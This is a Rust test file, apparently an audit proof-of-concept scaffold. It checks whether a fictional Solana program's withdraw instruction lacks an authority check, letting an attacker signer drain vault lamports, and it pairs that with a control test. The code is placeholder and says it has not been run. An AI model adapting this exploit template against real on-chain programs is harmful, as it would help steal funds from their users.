//! Fictional Harborlight scaffold: missing account check before a CPI /
//! lamport-moving instruction.
//!
//! Status: SKELETON ONLY. This file has not been compiled or run against
//! a real Harborlight program (Harborlight is fictional). Replace the
//! placeholder program id, instruction data, and account layout with the
//! audited program's real interface before drawing any conclusion.

use litesvm::LiteSVM;
use solana_sdk::{
    account::Account,
    instruction::{AccountMeta, Instruction},
    pubkey::Pubkey,
    signature::{Keypair, Signer},
    transaction::Transaction,
};

// Placeholder ids — replace with the audited program / vault accounts.
fn harborlight_program_id() -> Pubkey {
    Pubkey::new_unique() // TODO: real program id from the audited build
}

/// Build a LiteSVM instance preloaded with a fictional vault account.
///
/// Precondition under test: the vault is owned by Harborlight and holds
/// `vault_lamports`. The suspected bug is that `withdraw` (placeholder
/// discriminator `0`) does not verify the destination / authority account,
/// so an arbitrary signer can redirect lamports.
fn setup(vault_lamports: u64) -> (LiteSVM, Pubkey, Pubkey, Keypair) {
    let mut svm = LiteSVM::new();
    let program_id = harborlight_program_id();
    let vault = Pubkey::new_unique();
    let attacker = Keypair::new();

    // TODO: load the real compiled program, e.g.
    // svm.add_program_from_file(program_id, "target/deploy/harborlight.so")
    //     .expect("program .so must exist; build it first");

    // Fictional vault state: lamports only, empty data. Replace `data`
    // with the real account layout (discriminator + fields) as needed.
    svm.set_account(
        vault,
        Account {
            lamports: vault_lamports,
            data: vec![0u8; 8],
            owner: program_id,
            executable: false,
            rent_epoch: 0,
        },
    )
    .expect("set vault account");

    // Fund the attacker so the transaction can pay fees.
    svm.airdrop(&attacker.pubkey(), 1_000_000_000)
        .expect("airdrop attacker");

    (svm, program_id, vault, attacker)
}

fn withdraw_ix(program_id: Pubkey, vault: Pubkey, destination: Pubkey, authority: Pubkey) -> Instruction {
    // Placeholder instruction data: [discriminator=0][amount u64 LE].
    // Replace with the real Anchor discriminator / Borsh encoding.
    let amount: u64 = 500_000_000;
    let mut data = vec![0u8];
    data.extend_from_slice(&amount.to_le_bytes());

    Instruction {
        program_id,
        accounts: vec![
            AccountMeta::new(vault, false),
            AccountMeta::new(destination, false),
            // Suspected missing check: authority is a signer, but the
            // program may never compare it to the stored authority.
            AccountMeta::new_readonly(authority, true),
        ],
        data,
    }
}

#[test]
fn unauthorized_withdraw_moves_lamports() {
    let vault_before: u64 = 2_000_000_000;
    let (mut svm, program_id, vault, attacker) = setup(vault_before);
    let destination = attacker.pubkey();
    let dest_before = svm.get_balance(&destination).unwrap_or(0);

    let ix = withdraw_ix(program_id, vault, destination, attacker.pubkey());
    let tx = Transaction::new_signed_with_payer(
        &[ix],
        Some(&attacker.pubkey()),
        &[&attacker],
        svm.latest_blockhash(),
    );

    let result = svm.send_transaction(tx);
    assert!(result.is_ok(), "exploit tx should succeed if bug exists: {result:?}");

    // Impact assertion (lamports): vault loses, attacker gains, net of fees.
    let vault_after = svm.get_balance(&vault).unwrap_or(0);
    let dest_after = svm.get_balance(&destination).unwrap_or(0);
    assert_eq!(vault_before - vault_after, 500_000_000, "vault lamport delta");
    assert!(dest_after > dest_before, "attacker must gain lamports (minus fee)");
}

#[test]
fn control_precondition_removed_fails() {
    // Control case: remove the precondition — vault holds 0 lamports
    // (or, in the real program: use the legitimate authority / a vault
    // not owned by Harborlight). The same call must NOT move lamports.
    // If this control also "succeeds", the first test proves nothing.
    let (mut svm, program_id, vault, attacker) = setup(0);
    let destination = attacker.pubkey();

    let ix = withdraw_ix(program_id, vault, destination, attacker.pubkey());
    let tx = Transaction::new_signed_with_payer(
        &[ix],
        Some(&attacker.pubkey()),
        &[&attacker],
        svm.latest_blockhash(),
    );

    let result = svm.send_transaction(tx);
    assert!(result.is_err(), "control must fail with precondition removed");
    assert_eq!(svm.get_balance(&vault).unwrap_or(0), 0);
}
